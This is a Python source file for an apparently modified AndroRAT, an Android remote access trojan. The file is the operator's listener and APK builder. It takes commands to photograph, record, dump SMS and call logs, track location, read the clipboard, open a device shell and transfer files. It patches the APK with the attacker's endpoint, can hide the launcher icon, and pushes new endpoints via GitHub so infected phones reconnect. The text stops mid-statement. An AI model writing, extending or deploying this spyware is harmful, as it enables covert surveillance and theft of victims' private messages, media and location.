#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import base64
import binascii
import glob
import os
import pathlib
import platform
import queue
import re
import select
import shutil
import socket
import subprocess
import sys
import threading
import time

from logger import EventLog, RuntimeState

# ---------------------------------------------------------------------------
# Protocol constants.
#
# v2 (framed): after connect the client sends one plain banner line
#   "ANDRORAT2 <model>\n"
# and every following message in both directions is a length-prefixed frame:
#   <decimal byte length>\n<utf-8 payload of exactly that length>
# No in-band sentinels, no message-boundary guessing.
#
# legacy: the wire format the prebuilt (smali snapshot) APK speaks. Messages
# end with the in-band sentinel "END123". Kept for compatibility; the session
# layer below hardens it (whole-buffer sentinel scanning, idle coalescing,
# disconnect detection) but the format itself cannot be fixed client-side.
# ---------------------------------------------------------------------------

SENTINEL = "END123"
PROTOCOL_BANNER = "ANDRORAT2"
MAX_FRAME_BYTES = 32 * 1024 * 1024
MAX_TRANSFER_BYTES = 16 * 1000 * 1000  # 16 MB payload cap for file/audio/video

banner = ("\033[1m\033[91m\n" + r"""
                    _           _____         _______
    /\             | |         |  __ \     /\|__   __|
   /  \   _ __   __| |_ __ ___ | |__) |   /  \  | |
  / /\ \ | '_ \ / _` | '__/ _ \|  _  /   / /\ \ | |
 / ____ \| | | | (_| | | | (_) | | \ \  / ____ \| |
/_/    \_\_| |_|\__,_|_|  \___/|_|  \_\/_/    \_\_|
""" + "\033[93m                                       - By karma9874\n")


def stdOutput(type_=None):
    if type_ == "error":
        col = "31m"
        str_ = "ERROR"
    if type_ == "warning":
        col = "33m"
        str_ = "WARNING"
    if type_ == "success":
        col = "32m"
        str_ = "SUCCESS"
    if type_ == "info":
        return "\033[1m[\033[33m\033[0m\033[1m\033[33mINFO\033[0m\033[1m] "
    message = "\033[1m[\033[31m\033[0m\033[1m\033[" + col + str_ + "\033[0m\033[1m]\033[0m "
    return message


def animate(message):
    chars = "/—\\|"
    for char in chars:
        sys.stdout.write("\r" + stdOutput("info") + "\033[1m" + message + "\033[31m" + char + "\033[0m")
        time.sleep(.1)
        sys.stdout.flush()


def clearDirec():
    if platform.system() == 'Windows':
        clear = lambda: os.system('cls')
        direc = "\\"
    else:
        clear = lambda: os.system('clear')
        direc = "/"
    return clear, direc


clear, direc = clearDirec()

# ---------------------------------------------------------------------------
# Logging / state / command bus (shared by the CLI and the web console)
# ---------------------------------------------------------------------------

LOG = None
STATE = None
COMMAND_QUEUE = queue.Queue()


def get_log():
    global LOG
    if LOG is None:
        LOG = EventLog()
    return LOG


def get_state():
    global STATE
    if STATE is None:
        STATE = RuntimeState(get_log())
    return STATE


def _truncate(text, n=500):
    text = str(text)
    return text if len(text) <= n else text[:n] + " …(%d chars)" % len(text)


def _log_device_message(msg):
    """Route device output to the log with a sensible level."""
    log = get_log()
    lower = msg.lower()
    if any(word in lower for word in ("error", "failed", "cant transfer", "doesnt exist",
                                      "unknown command", "malformed", "not able", "unavailable")):
        log.warn("device", _truncate(msg))
    else:
        log.info("device", _truncate(msg))
    get_state().bump("messages")
    get_state().update(last_activity=time.time())


def ensure_dirs():
    """Create runtime output dirs. Called from entry points, never at import."""
    dumps = os.path.join(os.getcwd(), "Dumps")
    if not os.path.isdir(dumps):
        os.makedirs(dumps)
    return dumps


# ---------------------------------------------------------------------------
# Input validation
# ---------------------------------------------------------------------------

_IPV4_RE = re.compile(r"^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$")
_HOSTNAME_RE = re.compile(r"^(?=.{1,253}$)([A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$")


def is_valid_ip(ip):
    m = _IPV4_RE.match(ip or "")
    return bool(m) and all(map(lambda n: 0 <= int(n) <= 255, m.groups()))


def is_valid_host(host):
    """Accept an IPv4 literal or a DNS hostname (tunnel endpoints)."""
    if not host or len(host) > 253:
        return False
    if is_valid_ip(host):
        return True
    return bool(_HOSTNAME_RE.match(host))


def is_valid_port(port):
    try:
        value = int(port)
    except (TypeError, ValueError):
        return False
    return 1 <= value <= 65535


def is_safe_filename(name):
    """APK output names must be a plain basename the shell can never metachar."""
    return bool(name) and bool(re.match(r"^[A-Za-z0-9._-]+$", name)) and ".." not in name


def execute(command):
    """Run a command given as an argv list. Never through a shell."""
    return subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                          universal_newlines=True)


def executeCMD(command, queue_):
    result = execute(command)
    queue_.put(result)
    return result


def getpwd(name):
    return os.getcwd() + direc + name


def help():
    helper = """
    Usage:
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID
    takepic [cameraID]         --> Takes picture from camera
    screenshot                 --> captures the screen (OS consent prompt on device)
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [box]               --> returns sms of a provider box in a file
                                   (inbox, sent, draft, outbox, failed, queued, ...)
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a interactive shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
    """
    print(helper)


# ---------------------------------------------------------------------------
# Session: one buffered reader/writer over the socket for both protocol modes.
# ---------------------------------------------------------------------------

class SessionLost(Exception):
    """The device disconnected (EOF) or the link broke."""


class Session:
    """Buffered, timeout-aware message transport.

    mode "v2":     length-prefixed frames (no in-band sentinels).
    mode "legacy": sentinel-terminated payloads and one-shot text replies,
                   hardened with whole-buffer sentinel scanning, idle
                   coalescing for split replies, and disconnect detection.
    """

    MODE_V2 = "v2"
    MODE_LEGACY = "legacy"

    # legacy marker messages that are followed by a sentinel-terminated payload
    _LEGACY_PAYLOAD_MARKERS = ("IMAGE", "getLocation", "stopVideo123", "stopAudio", "callLogs", "screenshot")

    def __init__(self, sock, mode):
        self.sock = sock
        self.mode = mode
        self._buf = bytearray()
        self._stash = ""  # legacy bytes read past a message boundary

    # -- low level ---------------------------------------------------------

    def _recv_once(self, timeout):
        """One recv() into the buffer. False on timeout, raises on EOF."""
        self.sock.settimeout(timeout)
        try:
            data = self.sock.recv(65536)
        except socket.timeout:
            return False
        except (OSError, ConnectionError) as e:
            raise SessionLost(str(e))
        if data == b"":
            raise SessionLost("device closed the connection")
        self._buf.extend(data)
        return True

    def _read_line(self, timeout):
        """Read up to the next b'\\n' from the buffer (for frame headers)."""
        deadline = time.monotonic() + timeout if timeout is not None else None
        while True:
            idx = self._buf.find(b"\n")
            if idx != -1:
                line = bytes(self._buf[:idx])
                del self._buf[:idx + 1]
                return line.decode("UTF-8", "ignore")
            remaining = None if deadline is None else deadline - time.monotonic()
            if remaining is not None and remaining <= 0:
                raise socket.timeout()
            self._recv_once(remaining if remaining is not None else None)

    def _read_exactly(self, n, timeout):
        deadline = time.monotonic() + timeout if timeout is not None else None
        while len(self._buf) < n:
            remaining = None if deadline is None else deadline - time.monotonic()
            if remaining is not None and remaining <= 0:
                raise socket.timeout()
            self._recv_once(remaining if remaining is not None else None)
        data = bytes(self._buf[:n])
        del self._buf[:n]
        return data

    # -- v2 framed ----------------------------------------------------------

    def _recv_frame(self, timeout=None):
        header = self._read_line(timeout if timeout is not None else 600)
        header = header.strip()
        if not header.isdigit():
            raise SessionLost("corrupt frame header: %r" % header)
        length = int(header)
        if length < 0 or length > MAX_FRAME_BYTES:
            raise SessionLost("frame length out of range: %d" % length)
        payload = self._read_exactly(length, timeout if timeout is not None else 600)
        return payload.decode("UTF-8", "ignore")

    def _send_frame(self, text):
        data = text.encode("UTF-8")
        try:
            self.sock.sendall(str(len(data)).encode("UTF-8") + b"\n" + data)
        except (OSError, ConnectionError) as e:
            raise SessionLost(str(e))

    # -- legacy helpers ------------------------------------------------------

    @staticmethod
    def _split_sentinel(text):
        """Split at SENTINEL; the trailing newline after it is transport, not
        payload. Returns (before, after) or None when the sentinel is absent."""
        idx = text.find(SENTINEL)
        if idx == -1:
            return None
        after = text[idx + len(SENTINEL):]
        if after.startswith("\n"):
            after = after[1:]
        return text[:idx], after

    def _drain_buf(self):
        data = bytes(self._buf).decode("UTF-8", "ignore")
        self._buf.clear()
        return data

    def _read_until_sentinel(self, timeout, seed=""):
        """Accumulate until SENTINEL appears ANYWHERE in the whole buffer.

        Whole-buffer scanning fixes the split-sentinel hang; leftover bytes
        after the sentinel are kept for the next message (fixes merge)."""
        text = seed + self._drain_buf()
        deadline = time.monotonic() + timeout
        while True:
            split = self._split_sentinel(text)
            if split is not None:
                self._stash = split[1]
                return split[0]
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise SessionLost("timed out waiting for %s" % SENTINEL)
            if self._recv_once(min(remaining, 30)):
                text += self._drain_buf()

    def _read_coalesced(self, first_timeout, idle_timeout):
        """Read one legacy reply: wait for the first byte, then coalesce until
        the device goes quiet, so replies split across reads arrive whole."""
        if self._stash:
            text, self._stash = self._stash, ""
        elif self._buf:
            text = bytes(self._buf).decode("UTF-8", "ignore")
            self._buf.clear()
        else:
            if not self._recv_once(first_timeout):
                raise SessionLost("timed out waiting for device output")
            text = bytes(self._buf).decode("UTF-8", "ignore")
            self._buf.clear()
        while self._recv_once(idle_timeout):
            text += bytes(self._buf).decode("UTF-8", "ignore")
            self._buf.clear()
        return text

    # -- public API (both modes) ---------------------------------------------

    def send_command(self, command):
        """Send one interpreter command to the device."""
        if self.mode == self.MODE_V2:
            self._send_frame(command.strip())
        else:
            if not command.endswith("\n"):
                command += "\n"
            try:
                self.sock.sendall(command.encode("UTF-8"))
            except (OSError, ConnectionError) as e:
                raise SessionLost(str(e))

    def send_text(self, text):
        """Send raw protocol text (shell payloads, file uploads)."""
        if self.mode == self.MODE_V2:
            self._send_frame(text)
        else:
            try:
                self.sock.sendall(text.encode("UTF-8"))
            except (OSError, ConnectionError) as e:
                raise SessionLost(str(e))

    def read_message(self, first_timeout=120, idle_timeout=0.35):
        """Next dispatcher message ("IMAGE", "readSMS inbox", reply text, ...).

        legacy: coalesces split replies and peels the first line off a merged
        marker+payload stream, stashing the payload for read_payload()."""
        if self.mode == self.MODE_V2:
            return self._recv_frame(first_timeout)
        text = self._read_coalesced(first_timeout, idle_timeout)
        first, sep, rest = text.partition("\n")
        marker = first.strip()
        if marker == "SHELL" or marker.startswith("readSMS") or marker in self._LEGACY_PAYLOAD_MARKERS:
            self._stash = rest
            return marker
        return text

    def read_payload(self, timeout=600):
        """Read the data payload that follows a marker message.

        legacy: sentinel-terminated; v2: exactly one frame."""
        if self.mode == self.MODE_V2:
            return self._recv_frame(timeout)
        seed, self._stash = self._stash, ""
        return self._read_until_sentinel(timeout, seed)

    def read_shell_chunk(self, timeout=3):
        """Next chunk of shell output.

        legacy: sentinel-terminated chunk; returns None when the device goes
        quiet. v2: one frame (never idle-blocks past the frame)."""
        if self.mode == self.MODE_V2:
            return self._recv_frame(600)
        if self._stash:
            seed, self._stash = self._stash, ""
            split = self._split_sentinel(seed)
            if split is not None:
                self._stash = split[1]
                return split[0]
            text = seed + self._drain_buf()
        else:
            if not self._buf and not self._recv_once(timeout):
                return None
            text = self._drain_buf()
        deadline = time.monotonic() + 30
        while True:
            split = self._split_sentinel(text)
            if split is not None:
                self._stash = split[1]
                return split[0]
            if time.monotonic() > deadline:
                return text
            try:
                if self._recv_once(1):
                    text += self._drain_buf()
                elif not text:
                    return None
            except socket.timeout:
                if not text:
                    return None


def accept_session(server_sock):
    """Accept one device connection and detect its protocol mode."""
    conn, addr = server_sock.accept()
    conn.settimeout(20)
    probe = b""
    try:
        while b"\n" not in probe:
            chunk = conn.recv(4096)
            if chunk == b"":
                conn.close()
                raise SessionLost("device closed during handshake")
            probe += chunk
            if len(probe) > 4096:
                break
    except socket.timeout:
        probe = probe or b""
    first_line, _, rest = probe.partition(b"\n")
    if first_line.strip().startswith(PROTOCOL_BANNER.encode("UTF-8")):
        session = Session(conn, Session.MODE_V2)
        session._buf.extend(rest)
        model = first_line.strip()[len(PROTOCOL_BANNER):].strip().decode("UTF-8", "ignore")
        return session, addr, model
    session = Session(conn, Session.MODE_LEGACY)
    session._buf.extend(probe)
    return session, addr, ""


# ---------------------------------------------------------------------------
# Interpreter: dump handlers
# ---------------------------------------------------------------------------

def _save_blob(filename, data_b64, what):
    """Decode base64 into Dumps/<filename>; remove the file on bad data."""
    try:
        raw = base64.b64decode(data_b64)
    except (binascii.Error, ValueError):
        print(stdOutput("error") + "Not able to decode the " + what + "\n")
        return False
    with open(filename, 'wb') as fh:
        fh.write(raw)
    print(stdOutput("success") + "Succesfully Saved in \033[1m\033[32m" + getpwd(filename) + "\n")
    return True


def getImage(client):
    print(stdOutput("info") + "\033[0mTaking Image")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps" + direc + "Image_" + timestr + '.jpg'
    imageBuffer = client.read_payload().strip()
    if imageBuffer == "":
        print(stdOutput("error") + "Unable to connect to the Camera\n")
        get_log().warn("device", "camera capture failed or was refused")
        return
    if _save_blob(filename, imageBuffer, "Image"):
        get_log().info("session", "image saved to " + filename)


def getScreenshot(client):
    print(stdOutput("info") + "\033[0mCapturing Screen")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps" + direc + "Screenshot_" + timestr + '.png'
    data = client.read_payload().strip()
    if data == "":
        print(stdOutput("error") + "Unable to capture the screen "
              "(consent prompt declined or capture unsupported)\n")
        get_log().warn("device", "screen capture failed: empty payload "
                       "(declined consent dialog, or Android < 5)")
        return
    if _save_blob(filename, data, "Screenshot"):
        get_log().info("session", "screenshot saved to " + filename)


def readSMS(client, data):
    box = re.sub(r"[^A-Za-z0-9_-]", "", data or "") or "sms"
    print(stdOutput("info") + "\033[0mGetting " + box + " SMS")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps" + direc + box + "_" + timestr + '.txt'
    msg = client.read_payload()
    if not msg.strip():
        print(stdOutput("warning") + "No SMS to save\n")
        return
    with open(filename, 'w', errors="ignore", encoding="utf-8") as txt:
        txt.write(msg)
    print(stdOutput("success") + "Succesfully Saved in \033[1m\033[32m" + getpwd(filename) + "\n")


def getFile(filename, ext, data):
    fileData = "Dumps" + direc + filename + "." + ext
    if data.strip() in ("null", "None", ""):
        # legacy APKs send this after "Cant transfer Large File"
        print(stdOutput("error") + "File transfer failed on device side")
        return
    if not _save_blob(fileData, data, "File"):
        # decode failed: drop the partial dump, keep the session alive
        if os.path.exists(fileData):
            os.remove(fileData)


def putFile(filename):
    with open(filename, "rb") as fh:
        data = fh.read()
    return base64.b64encode(data).decode("UTF-8")


def split_getfile_payload(payload):
    """Parse 'name|_|ext|_|b64' robustly: exactly three fields, sane name/ext."""
    payload = payload.strip()
    if payload.endswith(SENTINEL):  # legacy transports append the marker
        payload = payload[:-len(SENTINEL)].strip()
    parts = payload.split("|_|")
    if len(parts) != 3:
        return None
    name, ext, data = (p.strip() for p in parts)
    name = os.path.basename(name.replace("\\", "/"))
    ext = re.sub(r"[^A-Za-z0-9]", "", ext) or "bin"
    if not name:
        return None
    return name, ext, data


def split_putfile_command(filename):
    """Split 'dir/name.ext' into (name, ext); names without a dot get 'bin'."""
    base = os.path.basename(filename.replace("\\", "/"))
    if not base:
        return None
    if "." in base:
        stem, _, ext = base.rpartition(".")
        ext = re.sub(r"[^A-Za-z0-9]", "", ext) or "bin"
    else:
        stem, ext = base, "bin"
    if not stem:  # e.g. ".hidden"
        stem = base.lstrip(".") or "file"
        ext = "bin"
    return stem, ext


def shell(client):
    command = ""
    pending_put = None
    shell_input = queue.Queue()
    _INPUT_ROUTE["queue"] = shell_input
    try:
        _shell_loop(client, shell_input)
    finally:
        _INPUT_ROUTE["queue"] = None


def _shell_loop(client, shell_input):
    pending_put = None
    while True:
        msg = client.read_shell_chunk()
        if msg is None:
            msg = ""
        tag = msg.strip()
        if tag == "getFile":
            payload = client.read_shell_chunk()
            parsed = split_getfile_payload(payload or "")
            if parsed:
                getFile(*parsed)
            else:
                print(stdOutput("error") + "Malformed file transfer from device")
        elif tag == "putFile":
            # device signals readiness; now the upload goes out
            if pending_put:
                stem, ext = split_putfile_command(pending_put)
                sending = "putFile" + "<" + stem + "<" + ext + "<" + putFile(pending_put)
                if client.mode == Session.MODE_LEGACY:
                    sending += SENTINEL + "\n"
                client.send_text(sending)
                print(stdOutput("success") + "Succesfully Uploaded the file \033[32m"
                      + stem + "." + ext + " in /sdcard/temp/")
                pending_put = None
        elif tag in ("Cant transfer Large File", "File Doesnt Exists"):
            print(stdOutput("error") + tag)
        elif tag == "Exiting":
            print("\033[1m\033[33m----------Exiting Shell----------\n")
            return
        else:
            for i in msg.split("\n"):
                print(i)
        print(" ")
        print("\033[1m\033[36mandroid@shell:~$\033[0m \033[1m", end="", flush=True)
        command = shell_input.get()
        if command.strip() == "clear":
            client.send_text("test")
            clear()
            continue
        if command.strip().startswith("put "):
            fname = command.strip()[4:].strip()
            path = pathlib.Path(fname)
            if not (path.exists() and path.is_file()):
                print(stdOutput("error") + "File not exist")
                continue
            if path.stat().st_size > MAX_TRANSFER_BYTES:
                print(stdOutput("error") + "File larger than %d bytes" % MAX_TRANSFER_BYTES)
                continue
            pending_put = fname
        client.send_text(command + "\n" if client.mode == Session.MODE_LEGACY else command)


def getLocation(sock):
    msg = sock.read_payload()
    for i in msg.split("\n"):
        print(i)
    print(" ")


def stopAudio(client):
    print(stdOutput("info") + "\033[0mDownloading Audio")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data = client.read_payload().strip()
    # AMR/AAC inside an MPEG-4 container: .m4a, not .mp3
    filename = "Dumps" + direc + "Audio_" + timestr + ".m4a"
    _save_blob(filename, data, "Audio File")


def stopVideo(client):
    print(stdOutput("info") + "\033[0mDownloading Video")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data = client.read_payload().strip()
    filename = "Dumps" + direc + "Video_" + timestr + '.mp4'
    _save_blob(filename, data, "Video")


def callLogs(client):
    print(stdOutput("info") + "\033[0mGetting Call Logs")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    msg = client.read_payload()
    filename = "Dumps" + direc + "Call_Logs_" + timestr + '.txt'
    if "No call logs" in msg:
        print(msg.strip())
        print(" ")
        return
    if not msg.strip():
        print(stdOutput("warning") + "Empty call log response\n")
        return
    with open(filename, 'w', errors="ignore", encoding="utf-8") as txt:
        txt.write(msg)
    if not os.path.getsize(filename):
        os.remove(filename)
        return
    print(stdOutput("success") + "Succesfully Saved in \033[1m\033[32m" + getpwd(filename) + "\033[0m")


# ---------------------------------------------------------------------------
# Interpreter: server loop
# ---------------------------------------------------------------------------

def _dispatch(client, msg):
    msg_stripped = msg.strip()
    _log_device_message(msg_stripped if len(msg_stripped) < 200 else msg_stripped[:200])
    handlers = {
        "IMAGE": getImage,
        "SHELL": shell,
        "getLocation": getLocation,
        "stopVideo123": stopVideo,
        "stopAudio": stopAudio,
        "callLogs": callLogs,
        "screenshot": getScreenshot,
        "help": lambda c: help(),
    }
    try:
        if msg_stripped in handlers:
            handlers[msg_stripped](client)
        elif msg_stripped.startswith("readSMS"):
            content = msg_stripped.split(" ")
            data = content[1] if len(content) > 1 else "unknown"
            readSMS(client, data)
        else:
            if "Unknown Command" in msg_stripped:
                print(stdOutput("error") + msg)
                get_log().warn("device", "device rejected an unknown command")
            elif "Hello there" in msg_stripped or msg_stripped.startswith(PROTOCOL_BANNER):
                print("\033[1m" + msg)
            else:
                print(msg)
    except SessionLost:
        raise
    except Exception as e:
        # one bad response must never kill the interpreter loop
        get_log().exception("session", e)
        print(stdOutput("error") + "handler failed: %s" % e)


_INPUT_ROUTE = {"queue": None}


def _cli_feeder(q):
    """Own stdin and route lines to the active consumer (shell session or
    the command bus). Exits cleanly without a TTY."""
    while True:
        try:
            line = input()
        except (EOFError, KeyboardInterrupt):
            return
        target = _INPUT_ROUTE["queue"] or q
        target.put(line)


def _next_command():
    """One interpreter command: CLI or web console, whichever comes first."""
    prompt = "\033[1m\033[36mInterpreter:/> \033[0m"
    print(prompt, end="", flush=True)
    command = COMMAND_QUEUE.get()
    return command


def session_loop(client, initial_msg=None):
    # whatever queued up while we were disconnected belongs to a dead session
    dropped = 0
    while True:
        try:
            COMMAND_QUEUE.get_nowait()
            dropped += 1
        except queue.Empty:
            break
    if dropped:
        get_log().warn("session", "dropped %d stale command(s) queued before connect" % dropped)

    msg = initial_msg
    while True:
        if msg is None:
            try:
                msg = client.read_message()
            except SessionLost as e:
                print(stdOutput("warning") + "Connection lost: %s" % e)
                get_log().warn("session", "connection lost: %s" % e)
                return
        _dispatch(client, msg)
        msg = None
        message_to_send = _next_command()
        if message_to_send.strip() == "exit":
            try:
                client.send_command("exit")
            except SessionLost:
                pass
            get_state().bump("commands")
            get_log().info("console", "command sent: 'exit'")
            get_log().info("session", "operator closed the session (exit)")
            print(" ")
            print("\033[1m\033[32m\t (∗ ･‿･)ﾉ゛\033[0m")
            return
        if message_to_send.strip() == "clear":
            try:
                client.send_command("clear")
            except SessionLost as e:
                print(stdOutput("warning") + "Connection lost: %s" % e)
                get_log().warn("session", "connection lost: %s" % e)
                return
            clear()
            continue
        try:
            client.send_command(message_to_send)
            get_log().info("console", "command sent: %r" % message_to_send.strip())
            get_state().bump("commands")
            get_state().update(last_activity=time.time())
        except SessionLost as e:
            print(stdOutput("warning") + "Connection lost: %s" % e)
            get_log().warn("session", "connection lost: %s" % e)
            return


def get_shell(ip, port, web_port=8787, web_host="127.0.0.1", web_token=None):
    ensure_dirs()
    log = get_log()
    state = get_state()
    soc = socket.socket(type=socket.SOCK_STREAM)
    try:
        soc.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        soc.bind((ip, int(port)))
    except Exception as e:
        print(stdOutput("error") + "\033[1m %s" % e)
        log.exception("server", e)
        sys.exit(1)

    soc.listen(2)
    listener = "%s:%s" % (ip, port)
    state.update(listener=listener, started_at=time.time())
    print(banner)
    print(stdOutput("info") + "Listening on \033[1m%s\033[0m (plaintext, unauthenticated)" % listener)
    log.info("server", "listener up on " + listener)

    if web_port:
        try:
            from dashboard import start_dashboard
            console = start_dashboard(state, log, COMMAND_QUEUE,
                                      dumps_dir=os.path.join(os.getcwd(), "Dumps"),
                                      host=web_host, port=int(web_port), token=web_token)
            url = "http://%s:%d" % (web_host, console.port)
            if web_token:
                url += "/?token=<web-token>"
            print(stdOutput("info") + "Web console at \033[1m\033[36m%s\033[0m" % url)
        except Exception as e:
            log.exception("web", e)
            print(stdOutput("warning") + "web console failed to start: %s" % e)

    # CLI input shares the command bus with the web console
    threading.Thread(target=_cli_feeder, args=(COMMAND_QUEUE,), daemon=True,
                     name="cli-feeder").start()

    while True:
        que = queue.Queue()
        t = threading.Thread(target=connection_checker, args=[soc, que])
        t.daemon = True
        t.start()
        while t.is_alive():
            animate("Waiting for Connections  ")
        t.join()
        result = que.get()
        if isinstance(result, Exception):
            print(" ")
            print(stdOutput("warning") + "Handshake failed: %s" % result)
            log.warn("session", "handshake failed: %s" % result)
            continue
        session, addr, model = result
        clear()
        peer = "".join(str(addr))
        print("\033[1m\033[33mGot connection from \033[31m" + peer
              + "\033[0m  (protocol: " + session.mode + (", model: " + model if model else "") + ")")
        print(" ")
        log.info("session", "device connected from %s (protocol %s%s)"
                 % (peer, session.mode, (", model " + model) if model else ""))
        state.update(connected=True, peer=peer, protocol=session.mode,
                     model=model or "unknown", connected_at=time.time(),
                     last_activity=time.time())
        initial = None
        if session.mode == Session.MODE_V2:
            initial = PROTOCOL_BANNER + (" " + model if model else "")
        try:
            session_loop(session, initial_msg=initial)
        except Exception as e:
            log.exception("session", e)
        finally:
            try:
                session.sock.close()
            except OSError:
                pass
            state.update(connected=False, peer=None, connected_at=None)
        print(stdOutput("info") + "Session closed. Listening again (the device reconnects on its own)...")
        log.info("session", "session closed; back to listening")


def connection_checker(socket_, queue_):
    try:
        queue_.put(accept_session(socket_))
    except Exception as e:  # SessionLost or handshake trouble
        queue_.put(e)


# ---------------------------------------------------------------------------
# APK build helpers
# ---------------------------------------------------------------------------

def extract_clinit_block(smali_text):
    m = re.search(r"\.method static constructor <clinit>\(\)V.*?\.end method", smali_text, re.S)
    return m


def patch_config_smali(smali_text, ip, port, icon_visible):
    """Patch config.smali content from validated values (single source: CLI).

    icon_visible=True keeps the launcher icon (sets the hidden flag to 0x0
    in the field's inverted semantics); returns the patched text.
    Raises ValueError when the expected assignments are not found, so a
    smali layout change can never silently corrupt the config."""
    m = extract_clinit_block(smali_text)
    if not m:
        raise ValueError("config.smali: <clinit> block not found")
    block = m.group(0)

    consts = list(re.finditer(r'const-string v0, "[^"]*"', block))
    if len(consts) < 2:
        raise ValueError("config.smali: expected 2 const-string assignments in <clinit>")
    ip_m, port_m = consts[0], consts[1]
    if not is_valid_ip(ip_m.group(0).split('"')[1]) and not is_valid_host(ip_m.group(0).split('"')[1]):
        raise ValueError("config.smali: first const-string is not a host: %r" % ip_m.group(0))
    if not is_valid_port(port_m.group(0).split('"')[1]):
        raise ValueError("config.smali: second const-string is not a port: %r" % port_m.group(0))

    block = block[:ip_m.start()] + 'const-string v0, "%s"' % ip + block[ip_m.end():]
    # offsets shifted only within the ip replacement (same length class); re-find port
    consts = list(re.finditer(r'const-string v0, "[^"]*"', block))
    port_m = consts[1]
    block = block[:port_m.start()] + 'const-string v0, "%s"' % port + block[port_m.end():]

    flag = "0x0" if icon_visible else "0x1"
    block, n = re.subn(r'const/4 v0, 0x[01]', 'const/4 v0, ' + flag, block, count=1)
    if n != 1:
        raise ValueError("config.smali: icon flag assignment not found")

    patched = smali_text[:m.start()] + block + smali_text[m.end():]
    validate_patched_config(patched, ip, port, flag)
    return patched


def validate_patched_config(smali_text, ip, port, flag):
    m = extract_clinit_block(smali_text)
    block = m.group(0)
    consts = [c.group(0).split('"')[1] for c in re.finditer(r'const-string v0, "[^"]*"', block)]
    if consts[0] != ip or consts[1] != port:
        raise ValueError("patched config does not carry the requested endpoint")
    if ("const/4 v0, " + flag) not in block:
        raise ValueError("patched config does not carry the requested icon flag")


def write_endpoint_file(host, port, path="tunnel_config.txt"):
    """Write the runtime endpoint override file consumed by the app's
    config.refresh(). A comment line means "use the build-time endpoint"."""
    with open(path, "w") as fh:
        fh.write("# generated by AndroRAT (%s:%s) -- valid host:port lines override "
                 "the build-time endpoint\n%s:%s\n" % (host, port, host, port))
    return path


def publish_endpoint(host, port, path="tunnel_config.txt"):
    """Write tunnel_config.txt and push it to GitHub (master) so already
    installed APKs reconnect to the new endpoint automatically.
    Returns (ok, message)."""
    write_endpoint_file(host, port, path)

    def _run(cmd):
        return subprocess.run(cmd, capture_output=True)

    try:
        r = _run(["git", "add", path])
        if r.returncode != 0:
            raise RuntimeError("git add failed")
        r = _run(["git", "commit", "-m", "tunnel: publish endpoint %s:%s" % (host, port)])
        if r.returncode != 0:
            out = (r.stdout + r.stderr).decode("utf-8", errors="replace")
            if "nothing to commit" in out or "no changes added" in out:
                return True, ("endpoint %s:%s already published; installed APKs will "
                              "reconnect to it" % (host, port))
            raise RuntimeError("git commit failed")
        r = _run(["git", "push", "origin", "HEAD:master"])
        if r.returncode != 0:
            detail = (r.stderr or r.stdout).decode("utf-8", errors="replace").strip()
            detail = detail.splitlines()[-1] if detail else ""
            raise RuntimeError("git push failed" + (": " + detail if detail else ""))
    except Exception as exc:
        return False, ("could not publish via git (%s). %s is updated locally -- push it "
                       "manually (`git push origin HEAD:master`) or edit tunnel_config.txt "
                       "on github.com; installed APKs pick up a new value within ~20s."
                       % (exc, path))
    return True, ("published endpoint %s:%s to github master -- installed APKs reconnect "
                  "within ~20 seconds (no rebuild/reinstall needed)" % (host, port))


def _find_java():
    """Locate a java executable: PATH, JAVA_HOME, then common install dirs.

    winget's silent Temurin MSI installs Java without the 'Add to PATH'
    feature -- on Windows we look in the usual places before giving up.
    """
    found = shutil.which("java")
    if found:
        return found
    exe = "java.exe" if os.name == "nt" else "java"
    candidates = []
    java_home = os.environ.get("JAVA_HOME")
    if java_home:
        candidates.append(os.path.join(java_home, "bin", exe))
    patterns = []
    if os.name == "nt":
        for root in (os.environ.get("ProgramFiles") or r"C:\Program Files",
                     os.environ.get("ProgramFiles(x86)") or r"C:\Program Files (x86)"):
            for vendor in ("Eclipse Adoptium", "Java", "Amazon Corretto", "Zulu"):
                patterns.append(os.path.join(root, vendor, "*", "bin", exe))
            patterns.append(os.path.join(root, "Android", "Android Studio", "jbr", "bin", exe))
    else:
        patterns += ["/usr/lib/jvm/*/bin/" + exe,
                     "/Library/Java/JavaVirtualMachines/*/Contents/Home/bin/" + exe]
    for pattern in patterns:
        for hit in sorted(glob.glob(pattern), reverse=True):
            candidates.append(hit)
    for path in candidates:
        if os.path.isfile(path):
            return path
    return None


def build(ip, port, output, icon=None):
    """Patch config.smali, build + sign the APK, restore the tree afterwards.

    `ip` may be an IPv4 literal or a DNS hostname (tunnel endpoints)."""
    if not (is_valid_ip(ip) or is_valid_host(ip)):
        print(stdOutput("error") + "Invalid host: %r" % ip)
        sys.exit(1)
    if not is_valid_port(port):
        print(stdOutput("error") + "Port must be between 1 and 65535, got %r" % port)
        sys.exit(1)
    outFileName = output if output else "karma.apk"
    if not outFileName.endswith(".apk"):
        outFileName += ".apk"
    if not is_safe_filename(os.path.basename(outFileName)):
        print(stdOutput("error") + "Output name must be a plain file name (letters, digits, . _ -)")
        sys.exit(1)

    # Build provenance: make stale-source builds impossible to miss (several
    # crash rounds were caused by testing an old evil.apk without git pull).
    try:
        head = subprocess.check_output(
